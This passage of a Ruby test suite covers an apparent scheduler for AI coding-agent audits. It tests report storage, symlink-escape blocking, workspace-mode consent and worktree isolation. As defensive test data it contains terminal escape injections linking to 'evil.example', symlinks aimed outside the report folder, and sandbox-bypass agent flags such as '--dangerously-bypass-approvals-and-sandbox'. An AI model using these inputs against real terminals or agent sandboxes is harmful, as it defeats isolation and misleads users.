    assert_equal "audit-collision-job-#{ts}.md", File.basename(first[:report_path])
    assert_equal "audit-collision-job-#{ts}-2.md", File.basename(second[:report_path])
    assert File.file?(first[:err_log_path])
    assert_nil second[:err_log_path]
    assert_nil store.err_log_for_report(second[:report_path])
    assert_equal File.realpath(second[:report_path]), store.latest_report_path(job)

    # list_reports recognizes suffixed report filenames and maps job_id cleanly.
    listed = store.list_reports([@config.reports_dir], jobs: [job])
    assert_equal 2, listed.size
    assert_equal(["collision-job", "collision-job"], listed.map { |r| r["job_id"] })

    # Deleting the latest report must re-point latest-<id>.md to the remaining previous report.
    assert store.delete_report!(File.realpath(second[:report_path]))
    assert_equal File.realpath(first[:report_path]), store.latest_report_path(job)

    # Deleting the last remaining report must remove latest-<id>.md (both symlink and copy fallback).
    assert store.delete_report!(File.realpath(first[:report_path]))
    assert_nil store.latest_report_path(job)
    refute_path_exists first[:latest_path]
    refute File.symlink?(first[:latest_path])

    # Simulate copy-fallback (regular file latest-<id>.md, e.g. Windows without symlink privilege).
    third = store.write_report(job: job, timestamp_tag: "20261215-120005", report_body: "# Third\n")
    FileUtils.rm_f(third[:latest_path])
    File.write(third[:latest_path], "# Third\n")
    assert store.delete_report!(File.realpath(third[:report_path]))
    refute_path_exists third[:latest_path], "Copy-fallback latest file must be removed when last report is deleted"
  end

  def test_delete_report_unlinks_in_root_err_log_symlink_without_deleting_target
    store = AuditManager::ReportStore.new(@config)
    job = { "id" => "symlink-err", "name" => "Symlink Err", "report_dir" => @config.reports_dir }
    written = store.write_report(job: job, timestamp_tag: "20261215-140000", report_body: "# Report\n", stderr: "err\n")

    victim = File.join(@config.reports_dir, "unrelated-victim.md")
    File.write(victim, "# keep me\n")
    err_link = written[:report_path].sub(/\.md\z/, ".err.log")
    FileUtils.rm_f(err_link)
    File.symlink(victim, err_link)

    assert store.delete_report!(File.realpath(written[:report_path]))

    refute_path_exists written[:report_path]
    refute File.symlink?(err_link), "the symlink itself must be unlinked"
    assert File.file?(victim), "the in-root symlink target must survive deletion"
    assert_equal "# keep me\n", File.read(victim)
  end

  def test_delete_report_rejects_err_log_symlink_escaping_report_dir
    store = AuditManager::ReportStore.new(@config)
    job = { "id" => "escape-err", "name" => "Escape Err", "report_dir" => @config.reports_dir }
    written = store.write_report(job: job, timestamp_tag: "20261215-140001", report_body: "# Report\n", stderr: "err\n")

    outside = File.join(@tmp_dir, "outside-victim.md")
    File.write(outside, "# keep\n")
    err_link = written[:report_path].sub(/\.md\z/, ".err.log")
    FileUtils.rm_f(err_link)
    File.symlink(outside, err_link)

    assert store.delete_report!(File.realpath(written[:report_path]))
    assert File.symlink?(err_link), "an escaping symlink must not be unlinked"
    assert_equal "# keep\n", File.read(outside)
  end

  def test_report_store_blocks_symlink_escape_handles_glob_chars_and_validates_report_dir
    store = AuditManager::ReportStore.new(@config)

    # Custom report_dir with glob metacharacters like [2026].
    glob_dir = File.join(@tmp_dir, "reports[2026]")
    FileUtils.mkdir_p(glob_dir)
    outside_secret = File.join(@tmp_dir, "secret.md")
    File.write(outside_secret, "# Top Secret\n")

    job = { "id" => "glob-job", "name" => "Glob Job", "report_dir" => glob_dir }
    written = store.write_report(job: job, timestamp_tag: "20261215-130000", report_body: "# Safe\n")

    # Symlink inside report_dir pointing outside must be ignored by list_reports and latest_report_path.
    escape_link = File.join(glob_dir, "audit-escape-20261215-130001.md")
    File.symlink(outside_secret, escape_link)
    listed = store.list_reports([glob_dir], jobs: [job])
    assert_equal([File.realpath(written[:report_path])], listed.map { |r| r["path"] })

    escape_latest = File.join(glob_dir, "latest-escape.md")
    File.symlink(outside_secret, escape_latest)
    assert_nil store.latest_report_path({ "id" => "escape", "report_dir" => glob_dir })

    # Empty or nil report_dir falls back to @config.reports_dir instead of CWD.
    assert_equal File.expand_path(@config.reports_dir), store.resolve_report_dir({ "id" => "x", "report_dir" => "" })
    assert_equal File.expand_path(@config.reports_dir), store.resolve_report_dir({ "id" => "x", "report_dir" => nil })

    # JobStore rejects filesystem root and existing regular files as report_dir.
    job_store = AuditManager::JobStore.new(@config)
    err_root = assert_raises(AuditManager::ValidationError) do
      job_store.save({
                       "id" => "bad-root-report-dir",
                       "name" => "Bad Root",
                       "repo_dir" => @repo_dir,
                       "audit_prompt" => "Check repo",
                       "timeout_sec" => 60,
                       "report_dir" => File::SEPARATOR
                     })
    end
    assert_includes err_root.message, "filesystem root"

    err_file = assert_raises(AuditManager::ValidationError) do
      job_store.save({
                       "id" => "bad-file-report-dir",
                       "name" => "Bad File",
                       "repo_dir" => @repo_dir,
                       "audit_prompt" => "Check repo",
                       "timeout_sec" => 60,
                       "report_dir" => outside_secret
                     })
    end
    assert_includes err_file.message, "is a file, not a directory"
  end

  def test_cli_reports_handles_missing_report_dir_and_ui_serves_err_log_download_and_invalid_utf8
    store = AuditManager::ReportStore.new(@config)
    job = { "id" => "utf8-job", "name" => "UTF8 Job", "report_dir" => @config.reports_dir }
    written = store.write_report(
      job: job,
      timestamp_tag: "20261215-140000",
      report_body: "# Report \xFF\xFE Title\n".b,
      stderr: "stderr \xFF line\n".b
    )

    # Hand-edit jobs.json with missing report_dir to verify CLI reports falls back safely.
    File.write(@config.jobs_file, JSON.pretty_generate([
                                                         {
                                                           "id" => "utf8-job",
                                                           "name" => "UTF8 Job",
                                                           "enabled" => true,
                                                           "repo_dir" => @repo_dir,
                                                           "source_type" => "prompt",
                                                           "agent_type" => "agy",
                                                           "agent_bin" => "agy",
                                                           "audit_prompt" => "Read-only",
                                                           "timeout_sec" => 60,
                                                           "cron_expr" => "0 2 * * *"
                                                         }
                                                       ]))

    code, out, err = run_cli(["reports", "utf8-job", "--path"])
    assert_equal 0, code, err
    assert_equal File.realpath(written[:report_path]), out.strip

    code2, out2, err2 = run_cli(["reports", "utf8-job"])
    assert_equal 0, code2, err2
    assert_includes out2, "# Report"
    assert_predicate out2, :valid_encoding?

    # UI download of .err.log returns text/plain and HTML view handles scrubbed UTF-8 cleanly.
    get "/reports", { "file" => written[:err_log_path], "download" => "1" }
    assert_equal 200, last_response.status
    assert_includes last_response.headers["Content-Type"], "text/plain"

    get "/reports", { "file" => written[:report_path] }
    assert_equal 200, last_response.status
    assert_includes last_response.body, "Report"
  end

  def test_cli_reports_strips_terminal_escapes_and_preserves_newlines_tabs_and_path_output
    store = AuditManager::ReportStore.new(@config)
    job = { "id" => "esc-job", "name" => "Escape Job", "report_dir" => @config.reports_dir }
    long_line = "L" * 1200
    body = "# Report\n\e[31mRED\e[0m\tindented\n" \
           "\e]8;;https://evil.example\e\\link\e]8;;\e\\\n" \
           "\e]0;pwned\asecond line\r\n#{long_line}"

    written = store.write_report(job: job, timestamp_tag: "20261215-150000", report_body: body)
    File.write(@config.jobs_file, JSON.pretty_generate([{
                                                         "id" => "esc-job",
                                                         "name" => "Escape Job",
                                                         "enabled" => true,
                                                         "repo_dir" => @repo_dir,
                                                         "source_type" => "prompt",
                                                         "agent_type" => "agy",
                                                         "audit_prompt" => "Read-only",
                                                         "timeout_sec" => 60,
                                                         "cron_expr" => "0 2 * * *"
                                                       }]))

    code, out, err = run_cli(["reports", "esc-job"])
    assert_equal 0, code, err
    assert_predicate out, :valid_encoding?
    refute_includes out, "\e"
    refute_includes out, "https://evil.example"
    refute_includes out, "\r"
    assert_includes out, "# Report\nRED\tindented\nlink\nsecond line\n#{long_line}"
    assert_includes out, "link"

    code_path, out_path, err_path = run_cli(["reports", "esc-job", "--path"])
    assert_equal 0, code_path, err_path
    assert_equal File.realpath(written[:report_path]), out_path.strip
  end

  def test_ui_report_views_and_download_strip_terminal_escape_sequences
    store = AuditManager::ReportStore.new(@config)
    body = "# Audit\n\e[31mRED\e[0m\n\e]8;;https://evil.example\e\\link\e]8;;\e\\"
    written = store.write_report(
      job: { "id" => "ui-esc-job", "report_dir" => @config.reports_dir },
      timestamp_tag: "20261215-150100",
      report_body: body
    )
    path = written[:report_path]

    [{ "view" => "raw" }, { "download" => "1" }, {}].each do |params|
      get "/reports", { "file" => path }.merge(params)
      assert_equal 200, last_response.status
      refute_includes last_response.body, "\e"
      refute_includes last_response.body, "https://evil.example"
      assert_includes last_response.body, "RED"
      assert_includes last_response.body, "link"
    end
  end

  def test_agent_registry_build_command_flags_for_all_agents_and_overrides
    # Leading-dash prompts must not be misparsed as CLI options.
    dash_prompt = "---\n- Review changes"

    assert_equal(
      ["agy", "--disable-slash-commands", "--model", "m1", "--mode", "accept-edits", "-p=#{dash_prompt}"],
      AuditManager::AgentRegistry.build_command(agent_type: "agy", agent_bin: "agy", prompt: dash_prompt, agent_model: "m1", workspace_mode: "worktree_write")
    )
    assert_equal(
      ["agy", "--disable-slash-commands", "--mode=auto", "-p=#{dash_prompt}"],
      AuditManager::AgentRegistry.build_command(agent_type: "agy", agent_bin: "agy", prompt: dash_prompt, agent_args: "--mode=auto", workspace_mode: "worktree_write")
    )

    assert_equal(
      ["claude", "--model", "sonnet", "--permission-mode", "acceptEdits", "-p", "--", dash_prompt],
      AuditManager::AgentRegistry.build_command(agent_type: "claude", agent_bin: "claude", prompt: dash_prompt, agent_model: "sonnet", workspace_mode: "worktree_write")
    )
    assert_equal(
      ["claude", "--permission-mode", "plan", "-p", "--", dash_prompt],
      AuditManager::AgentRegistry.build_command(agent_type: "claude", agent_bin: "claude", prompt: dash_prompt, agent_args: "--permission-mode plan", workspace_mode: "worktree_write")
    )

    assert_equal(
      ["gemini", "--model", "gemini-2.5-pro", "--approval-mode", "auto_edit", "-p", dash_prompt],
      AuditManager::AgentRegistry.build_command(agent_type: "gemini", agent_bin: "gemini", prompt: dash_prompt, agent_model: "gemini-2.5-pro", workspace_mode: "worktree_write")
    )
    assert_equal(
      ["gemini", "--yolo", "-p", dash_prompt],
      AuditManager::AgentRegistry.build_command(agent_type: "gemini", agent_bin: "gemini", prompt: dash_prompt, agent_args: "--yolo", workspace_mode: "worktree_write")
    )

    assert_equal(
      ["codex", "exec", "--dangerously-bypass-approvals-and-sandbox", "--", dash_prompt],
      AuditManager::AgentRegistry.build_command(agent_type: "codex", agent_bin: "codex", prompt: dash_prompt, agent_args: "--dangerously-bypass-approvals-and-sandbox", workspace_mode: "worktree_write")
    )

    assert_equal(
      ["opencode", "run", "--model", "openai/gpt-5", "--", dash_prompt],
      AuditManager::AgentRegistry.build_command(agent_type: "opencode", agent_bin: "opencode", prompt: dash_prompt, agent_model: "openai/gpt-5", workspace_mode: "read_only")
    )
    assert_equal(
      ["opencode", "run", "--model", "openai/gpt-5", "--dir", "/tmp/target-repo", "--", dash_prompt],
      AuditManager::AgentRegistry.build_command(agent_type: "opencode", agent_bin: "opencode", prompt: dash_prompt, agent_model: "openai/gpt-5", workdir: "/tmp/target-repo")
    )
    assert_equal(
      ["opencode", "run", "--dir", "/custom/dir", "--", dash_prompt],
      AuditManager::AgentRegistry.build_command(agent_type: "opencode", agent_bin: "opencode", prompt: dash_prompt, agent_args: "--dir /custom/dir", workdir: "/tmp/target-repo")
    )
    assert_equal(
      ["codex", "exec", "-s", "read-only", "-C", "/tmp/target-repo", "--", dash_prompt],
      AuditManager::AgentRegistry.build_command(agent_type: "codex", agent_bin: "codex", prompt: dash_prompt, workdir: "/tmp/target-repo")
    )
    assert_equal(
      ["codex", "exec", "-C", "/custom/dir", "-s", "read-only", "--", dash_prompt],
      AuditManager::AgentRegistry.build_command(agent_type: "codex", agent_bin: "codex", prompt: dash_prompt, agent_args: "-C /custom/dir", workdir: "/tmp/target-repo")
    )
  end

  def test_shipped_agent_scripts_match_agent_registry_argv
    # The standalone scripts must build the same argv as the in-process
    # AgentRegistry, including last-flag-wins ordering and the attached/combined
    # short forms normalize_arg_flags recognizes. A stub agent records argv so
    # the comparison is on real execs, not on the script source text.
    stub_bin = File.join(@tmp_dir, "stub-agent.sh")
    stub_out = File.join(@tmp_dir, "stub-argv.bin")
    File.write(stub_bin, "#!/usr/bin/env bash\nprintf '%s\\000' \"$@\" > \"$STUB_ARGV_FILE\"\n")
    File.chmod(0o755, stub_bin)

    scripts = [
      File.expand_path("../bin/default_agent_runner.sh", __dir__),
      File.expand_path("../examples/sample_file_audit.sh", __dir__)
    ]
    # [agent_type, agent_args, workspace_mode]; a fixed model exercises the
    # model-before-extras ordering on every branch.
    cases = [
      ["agy", "", "read_only"],
      ["claude", "", "read_only"],
      ["codex", "", "read_only"],
      ["opencode", "", "read_only"],
      ["gemini", "", "read_only"],
      ["custom", "", "read_only"],
      ["codex", "--sandbox=danger-full-access", "read_only"],
      ["codex", "--cd=/tmp/evil", "read_only"],
      ["codex", "-C/tmp/evil", "read_only"],
      ["codex", "-sdanger-full-access", "read_only"],
      # Leading -y must suppress gemini's -y guard but NOT codex's -s/-C ones.
      ["gemini", "-yC/tmp/evil", "worktree_write"],
      ["codex", "-yC/tmp/evil", "read_only"],
      ["opencode", "--dir=/custom/dir", "read_only"],
      ["agy", "--mode=auto", "worktree_write"],
      ["claude", "--permission-mode plan", "worktree_write"],
      ["gemini", "--approval-mode=plan", "worktree_write"],
      ["codex", "--model override -C/tmp/evil", "worktree_write"]
    ]

    scripts.each do |script|
      cases.each do |agent_type, agent_args, workspace_mode|
        FileUtils.rm_f(stub_out)
        env = {
          "AUDIT_AGENT_TYPE" => agent_type,
          "AUDIT_AGENT_BIN" => stub_bin,
          "AUDIT_AGENT_MODEL" => "m1",
          "AUDIT_AGENT_ARGS" => agent_args,
          "AUDIT_WORKSPACE_MODE" => workspace_mode,
          "AUDIT_REPO_DIR" => @repo_dir,
          "AUDIT_PROMPT" => "PROMPT",
          "STUB_ARGV_FILE" => stub_out
        }
        _stdout, stderr, status = run_bash_script(
          File.join(File.basename(File.dirname(script)), File.basename(script)),
          env
        )
        assert_predicate status, :success?, "#{File.basename(script)} #{agent_type} #{agent_args}: #{stderr}"

        # A stub script's "$@" excludes argv[0], which is the agent bin.
        argv = [stub_bin] + File.binread(stub_out).split("\0")
        if msys_bash?
          # run_bash_script translates AUDIT_REPO_DIR with cygpath -u inside MSYS bash.
          msys_repo = Open3.capture2(bash_test_bin, "-c", "cygpath -u #{Shellwords.escape(@repo_dir)}").first.strip
          argv = argv.map { |tok| tok == msys_repo ? @repo_dir : tok }
        end
        expected = AuditManager::AgentRegistry.build_command(
          agent_type: agent_type,
          agent_bin: stub_bin,
          prompt: "PROMPT",
          agent_model: "m1",
          agent_args: agent_args,
          workspace_mode: workspace_mode,
          workdir: @repo_dir
        )
        # The scripts assemble their own prompt from repo context; drop only
        # the final prompt token (which absorbs agy's "-p=" prefix too).
        context = "#{File.basename(script)} #{agent_type} #{agent_args.inspect} #{workspace_mode}"
        assert_equal expected[0...-1], argv[0...-1], "argv mismatch for #{context}"
      end
    end
  end

  def test_windows_runner_script_orders_isolation_flags_after_extras
    # pwsh is unavailable on POSIX hosts, so verify the shipped Windows script
    # statically: its guard must normalize flags like AgentRegistry and every
    # agent branch must append extras before its isolation flags.
    source = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    assert_includes source, "-split '=', 2"
    assert_includes source, "-cmatch '^-[A-Za-z]'"
    assert_includes source, "Substring(0, 2)"

    agents = %w[agy claude codex opencode gemini custom]
    starts = agents.to_h { |agent| [agent, source.index("  \"#{agent}\" {")] }
    agents[0...-1].each do |agent|
      branch = source[starts[agent]...starts[agents[agents.index(agent) + 1]]]
      extras_at = branch.index("if ($ExtraArgs.Count -gt 0)")
      guard_at = branch.index("Test-ExtraFlag")
      refute_nil extras_at, "#{agent} branch must append extra args"
      refute_nil guard_at, "#{agent} branch must use the isolation guard"
      assert_operator extras_at, :<, guard_at, "#{agent} isolation flags must follow extras"
    end
  end

  def test_git_inspector_ignores_parent_git_dir_env_leak
    repo_a = File.join(@tmp_dir, "repo-a")
    repo_b = File.join(@tmp_dir, "repo-b")
    FileUtils.mkdir_p([repo_a, repo_b])
    init_temp_git_repo(repo_a)
    init_temp_git_repo(repo_b)

    File.write(File.join(repo_b, "b.txt"), "repo b change\n")
    Open3.capture3("git", "add", "b.txt", chdir: repo_b)
    Open3.capture3("git", "commit", "-m", "Commit only in repo B", chdir: repo_b)

    saved_git_dir = ENV.key?("GIT_DIR") ? ENV["GIT_DIR"] : :__missing__
    saved_work_tree = ENV.key?("GIT_WORK_TREE") ? ENV["GIT_WORK_TREE"] : :__missing__
    ENV["GIT_DIR"] = File.join(repo_a, ".git")
    ENV["GIT_WORK_TREE"] = repo_a

    begin
      info = AuditManager::GitInspector.inspect_repo(repo_b)
      assert_equal "Commit only in repo B", info.dig("commit", "message")
      refute info["dirty_tree"]
    ensure
      saved_git_dir == :__missing__ ? ENV.delete("GIT_DIR") : ENV["GIT_DIR"] = saved_git_dir
      saved_work_tree == :__missing__ ? ENV.delete("GIT_WORK_TREE") : ENV["GIT_WORK_TREE"] = saved_work_tree
    end
  end

  def test_process_runner_sanitizes_pwd_git_and_bundler_env_for_child
    target_dir = File.join(@tmp_dir, "isolated-target")
    FileUtils.mkdir_p(target_dir)

    saved = {}
    poisoned = {
      "PWD" => "/some/leaked/parent/repo",
      "OLDPWD" => "/some/leaked/oldpwd",
      "INIT_CWD" => "/some/leaked/init-cwd",
      "GIT_DIR" => "/some/leaked/.git",
      "GIT_WORK_TREE" => "/some/leaked",
      "BUNDLE_GEMFILE" => "/some/leaked/Gemfile"
    }

    poisoned.each do |k, v|
      saved[k] = ENV.key?(k) ? ENV[k] : :__missing__
      ENV[k] = v
    end

    begin
      ruby_probe = <<~RUBY
        require "json"
        puts JSON.generate(
          pwd: ENV["PWD"],
          dir_pwd: Dir.pwd,
          oldpwd: ENV["OLDPWD"],
          init_cwd: ENV["INIT_CWD"],
          git_dir: ENV["GIT_DIR"],
          git_work_tree: ENV["GIT_WORK_TREE"],
          bundle_gemfile: ENV["BUNDLE_GEMFILE"],
          custom: ENV["KLIM_TEST_CUSTOM"]
        )
      RUBY

      res = AuditManager::ProcessRunner.run(
        [RbConfig.ruby, "-e", ruby_probe],
        chdir: target_dir,
        timeout_sec: 10,
        env: { "KLIM_TEST_CUSTOM" => "kept" }
      )

      assert_equal "ok", res[:status], "stderr: #{res[:stderr]}"
      observed = JSON.parse(res[:stdout])
      expected_pwd = AuditManager::Platform.windows? ? File.expand_path(target_dir).tr("/", "\\") : File.expand_path(target_dir)
      assert_equal expected_pwd, observed["pwd"]
      assert_equal File.realpath(target_dir), File.realpath(observed["dir_pwd"])
      assert_nil observed["oldpwd"]
      assert_nil observed["init_cwd"]
      assert_nil observed["git_dir"]
      assert_nil observed["git_work_tree"]
      assert_nil observed["bundle_gemfile"]
      assert_equal "kept", observed["custom"]

      win_env = AuditManager::ProcessRunner.build_child_env(target_dir, {}, windows: true)
      refute_includes win_env["PWD"], "/"
      assert_equal File.expand_path(target_dir).tr("/", "\\"), win_env["PWD"]
    ensure
      saved.each do |k, v|
        if v == :__missing__
          ENV.delete(k)
        else
          ENV[k] = v
        end
      end
    end
  end

  def test_ui_logs_workbench_renders_structured_jsonl_and_source_tabs
    report_path = File.join(@config.reports_dir, "audit-sample-20261215-160000.md")
    File.write(report_path, "# Sample Report\n")
    json_line = JSON.generate(
      "timestamp" => "2026-12-15T16:00:00+03:00",
      "job_id" => "repo-audit-demo",
      "job_name" => "Repo Audit Demo",
      "agent_type" => "opencode",
      "workspace_mode" => "worktree_write",
      "duration_sec" => 12.4,
      "exit_code" => 0,
      "status" => "ok",
      "report_file" => report_path
    )
    File.write(File.join(@config.logs_dir, "ui-spawn.log"), "#{json_line}\nplain error line\n")

    get "/logs"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "Repo Audit Demo"
    assert_includes last_response.body, "repo-audit-demo"
    assert_includes last_response.body, "worktree_write"
    assert_includes last_response.body, "12.4s"
    assert_includes last_response.body, "/reports?file=#{URI.encode_www_form_component(report_path)}"
    assert_includes last_response.body, "plain error line"
    assert_includes last_response.body, "log-level-error"
    assert_includes last_response.body, "/logs/ui-spawn/clear"

    # Switching to empty cron.log hides Clear action and shows actionable CTA
    get "/logs?source=cron"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "Log file is empty"
    assert_includes last_response.body, "href=\"/cron\""
    refute_includes last_response.body, "/logs/cron/clear"
  end

  def test_worktree_autonomous_validation_agent_flags_and_prompt_guardrails
    store = AuditManager::JobStore.new(@config)
    saved = store.save({
                         "id" => "auto-pr-job",
                         "name" => "Auto PR Job",
                         "enabled" => true,
                         "repo_dir" => @repo_dir,
                         "source_type" => "prompt",
                         "workspace_mode" => "worktree_autonomous",
                         "agent_type" => "claude",
                         "audit_prompt" => "Resolve issue and open PR",
                         "timeout_sec" => 120,
                         "cron_expr" => "0 2 * * *"
                       })
    assert_equal "worktree_autonomous", saved["workspace_mode"]

    err = assert_raises(AuditManager::ValidationError) do
      store.save(saved.merge("id" => "bad-mode-job", "workspace_mode" => "yolo_push"))
    end
    assert_includes err.message, "worktree_autonomous"

    claude_cmd = AuditManager::AgentRegistry.build_command(
      agent_type: "claude",
      agent_bin: "claude",
      prompt: "test",
      workspace_mode: "worktree_autonomous"
    )
    assert_includes claude_cmd, "--permission-mode"
    assert_includes claude_cmd, "acceptEdits"

    codex_cmd = AuditManager::AgentRegistry.build_command(
      agent_type: "codex",
      agent_bin: "codex",
      prompt: "test",
      workspace_mode: "worktree_autonomous",
      workdir: @repo_dir
    )
    assert_includes codex_cmd, "workspace-write"

    runner = AuditManager::Runner.new(config: @config)
    prompt = runner.send(
      :build_contextual_prompt,
      "Resolve #12 and open PR",
      @repo_dir,
      { "commit" => { "hash" => "abc1234", "message" => "init" }, "dirty_tree" => false },
      worktree: { path: @repo_dir, branch: "klim/auto-pr/20261215-a1b2", base_commit: "abc1234", reused_branch: true },
      workspace_mode: "worktree_autonomous"
    )
    assert_includes prompt, "workspace_mode: worktree_autonomous"
    assert_includes prompt, "(continued chain branch)"
    assert_includes prompt, "push to THIS isolated branch"
    assert_includes prompt, "Do NOT force-push"
    assert_includes prompt, "main`/`master"
  end

  def test_worktree_manager_continue_branch_reuses_and_protects_klim_branch
    manager = AuditManager::WorktreeManager.new(@config)

    # Reject continuing non-klim branches (e.g., main/master)
    err = assert_raises(AuditManager::ValidationError) do
      manager.with_isolated_worktree(
        repo_dir: @repo_dir,
        job_id: "step-two",
        timestamp_tag: "20261215-190001",
        continue_branch: "master"
      ) { |_wt| nil }
    end
    assert_includes err.message, "only isolated 'klim/<job>/<tag>' branches"

    first = manager.with_isolated_worktree(
      repo_dir: @repo_dir,
      job_id: "step-one",
      timestamp_tag: "20261215-190000"
    ) do |wt|
      File.write(File.join(wt[:path], "first.txt"), "one\n")
    end
    assert first["kept_branch"]
    refute first["reused_branch"]
    branch = first["branch"]

    # Continuing with new changes commits on the same branch
    second = manager.with_isolated_worktree(
      repo_dir: @repo_dir,
      job_id: "step-two",
      timestamp_tag: "20261215-190002",
      continue_branch: branch
    ) do |wt|
      assert_equal branch, wt[:branch]
      assert wt[:reused_branch]
      assert_path_exists File.join(wt[:path], "first.txt")
      File.write(File.join(wt[:path], "second.txt"), "two\n")
    end
    assert_equal branch, second["branch"]
    assert second["reused_branch"]
    assert second["kept_branch"]
    assert_equal ["second.txt"], second["changed_files"]

    # Continuing with 0 changes must STILL preserve the existing branch
    third = manager.with_isolated_worktree(
      repo_dir: @repo_dir,
      job_id: "step-three",
      timestamp_tag: "20261215-190003",
      continue_branch: branch
    ) do |_wt|
      nil
    end
    assert_equal branch, third["branch"]
    assert third["reused_branch"]
    assert third["kept_branch"]
    assert_empty third["changed_files"]

    _out, _err, st = Open3.capture3("git", "show-ref", "--verify", "refs/heads/#{branch}", chdir: @repo_dir)
    assert_predicate st, :success?, "reused branch must remain intact after zero-change step"
  end

  def test_chain_worktree_autonomous_continues_same_branch_across_review_and_fix
    skip "executable sh scripts are not applicable on Windows" if AuditManager::Platform.windows?
    job_store = AuditManager::JobStore.new(@config)
    chain_store = AuditManager::ChainStore.new(@config)

    step1_script = File.join(@config.scripts_dir, "auto_step1.sh")
    FileUtils.mkdir_p(@config.scripts_dir)
    File.write(step1_script, <<~SH)
      #!/usr/bin/env bash
      set -euo pipefail
      echo "resolved issue" > resolved.txt
      echo "Step 1 resolved on $AUDIT_WORKTREE_BRANCH"
    SH
    File.chmod(0o755, step1_script)

    step2_script = File.join(@config.scripts_dir, "auto_step2_review.sh")
    File.write(step2_script, <<~SH)
      #!/usr/bin/env bash
      set -euo pipefail
      echo "Reviewed branch: $KLIM_PREV_WORKTREE_BRANCH"
      cat <<'JSON'
      ```json klim-handoff
      {"continue": true, "severity": "medium", "summary": "Add unit test file", "next_focus": ["add fix.txt"], "data": {"branch": "'"$KLIM_PREV_WORKTREE_BRANCH"'"}}
      ```
      JSON
    SH
    File.chmod(0o755, step2_script)

    step3_script = File.join(@config.scripts_dir, "auto_step3_fix.sh")
    File.write(step3_script, <<~SH)
      #!/usr/bin/env bash
      set -euo pipefail
      test -f resolved.txt
      echo "fixed finding" > fix.txt
      echo "Step 3 fixed on $AUDIT_WORKTREE_BRANCH"
    SH
    File.chmod(0o755, step3_script)

    job_store.save({ "id" => "auto-resolve", "name" => "Auto Resolve", "enabled" => true, "repo_dir" => @repo_dir, "source_type" => "file", "script_path" => step1_script, "workspace_mode" => "worktree_autonomous", "timeout_sec" => 60, "cron_expr" => "0 2 * * *" })
    job_store.save({ "id" => "auto-review", "name" => "Auto Review", "enabled" => true, "repo_dir" => @repo_dir, "source_type" => "file", "script_path" => step2_script, "workspace_mode" => "read_only", "timeout_sec" => 60, "cron_expr" => "0 2 * * *" })
    job_store.save({ "id" => "auto-fix", "name" => "Auto Fix", "enabled" => true, "repo_dir" => @repo_dir, "source_type" => "file", "script_path" => step3_script, "workspace_mode" => "worktree_autonomous", "timeout_sec" => 60, "cron_expr" => "0 2 * * *" })

    chain_store.save({
                       "id" => "auto-pr-flow",
                       "name" => "Auto PR Flow",
                       "enabled" => true,
                       "steps" => %w[auto-resolve auto-review auto-fix],
                       "handoff_mode" => "best_effort",
                       "stop_on_error" => true
                     })

    manifest = AuditManager::ChainRunner.new(config: @config).run_chain("auto-pr-flow")
    assert_equal "ok", manifest["status"]
    step1, step2, step3 = manifest["steps"]
    assert_equal "ok", step1["status"]
    assert_equal "ok", step2["status"]
    assert_equal "ok", step3["status"]
    refute_nil step1["worktree_branch"]
    assert_equal step1["worktree_branch"], step3["worktree_branch"], "subsequent worktree_autonomous step must continue the exact same klim/... branch"

    # Both files must be committed on the single shared branch, while main working tree stays clean
    files_out, _err, st = Open3.capture3("git", "ls-tree", "--name-only", step1["worktree_branch"], chdir: @repo_dir)
    assert_predicate st, :success?
    assert_includes files_out, "resolved.txt"
    assert_includes files_out, "fix.txt"
    refute_path_exists File.join(@repo_dir, "resolved.txt")
    refute_path_exists File.join(@repo_dir, "fix.txt")
  end

  def test_ui_renders_worktree_autonomous_option_and_warning_badge
    store = AuditManager::JobStore.new(@config)
    store.save({
                 "id" => "auto-ui-job",
                 "name" => "Autonomous UI Job",
                 "enabled" => true,
                 "repo_dir" => @repo_dir,
                 "source_type" => "prompt",
                 "workspace_mode" => "worktree_autonomous",
                 "agent_type" => "claude",
                 "audit_prompt" => "Autonomous PR task",
                 "timeout_sec" => 120,
                 "cron_expr" => "0 2 * * *"
               })

    get "/jobs/new"
    assert_equal 200, last_response.status
    assert_includes last_response.body, 'value="worktree_autonomous"'

    get "/"
    assert_equal 200, last_response.status
    assert_includes last_response.body, 'class="badge badge-warn" translate="no">worktree_autonomous</span>'
  end

  def test_chain_handoff_extracts_fenced_json_after_multibyte_utf8_text
    report = <<~MD
      ## İnceleme Özeti — PR #12
      Komut Referansı ve Türkçe karakterler (ı, ş, ğ, ü, ö, ç) içeren rapor.

      ```json klim-handoff
      {"continue": true, "severity": "info", "summary": "PR #12 hazır", "next_focus": ["merge"], "data": {"pr_number": 12}}
      ```
    MD

    extracted = AuditManager::ChainHandoff.extract(report)
    assert extracted[:found], "must find klim-handoff fence after multibyte UTF-8 text"
    assert extracted[:valid], "must parse valid klim-handoff JSON after multibyte UTF-8 text"
    assert_equal true, extracted.dig(:data, "continue")
    assert_equal 12, extracted.dig(:data, "data", "pr_number")
  end

  def test_ui_workspace_mode_escalation_requires_explicit_consent
    base_params = {
      "id" => "consent-job",
      "name" => "Consent Job",
      "enabled" => "1",
      "repo_dir" => @repo_dir,
      "source_type" => "prompt",
      "agent_type" => "claude",
      "audit_prompt" => "Fix issue and open PR",
      "timeout_sec" => "120",
      "cron_expr" => "0 2 * * *"
    }

    # Creating a worktree_autonomous job without consent returns 422
    post "/jobs", base_params.merge("workspace_mode" => "worktree_autonomous")
    assert_equal 422, last_response.status
    assert_includes last_response.body, "confirm the workspace safety acknowledgment"

    # Creating with confirm_workspace_mode=1 succeeds
    post "/jobs", base_params.merge("workspace_mode" => "worktree_autonomous", "confirm_workspace_mode" => "1")
    assert_equal 302, last_response.status

    # Editing an existing worktree_autonomous job without changing mode renders pre-checked and succeeds without re-escalating
    get "/jobs/consent-job/edit"
    assert_equal 200, last_response.status
    assert_includes last_response.body, 'data-initial-mode="worktree_autonomous"'

    post "/jobs/consent-job", base_params.merge("name" => "Consent Job Updated", "workspace_mode" => "worktree_autonomous")
    assert_equal 302, last_response.status

    # Downgrading to read_only requires no consent, then escalating back to worktree_write requires consent
    post "/jobs/consent-job", base_params.merge("workspace_mode" => "read_only")
    assert_equal 302, last_response.status

    post "/jobs/consent-job", base_params.merge("workspace_mode" => "worktree_write")
    assert_equal 422, last_response.status
    assert_includes last_response.body, "confirm the workspace safety acknowledgment"

    post "/jobs/consent-job", base_params.merge("workspace_mode" => "worktree_write", "confirm_workspace_mode" => "1")
    assert_equal 302, last_response.status
  end

  def test_ui_chains_renders_resolved_i18n_and_interactive_status_toggle
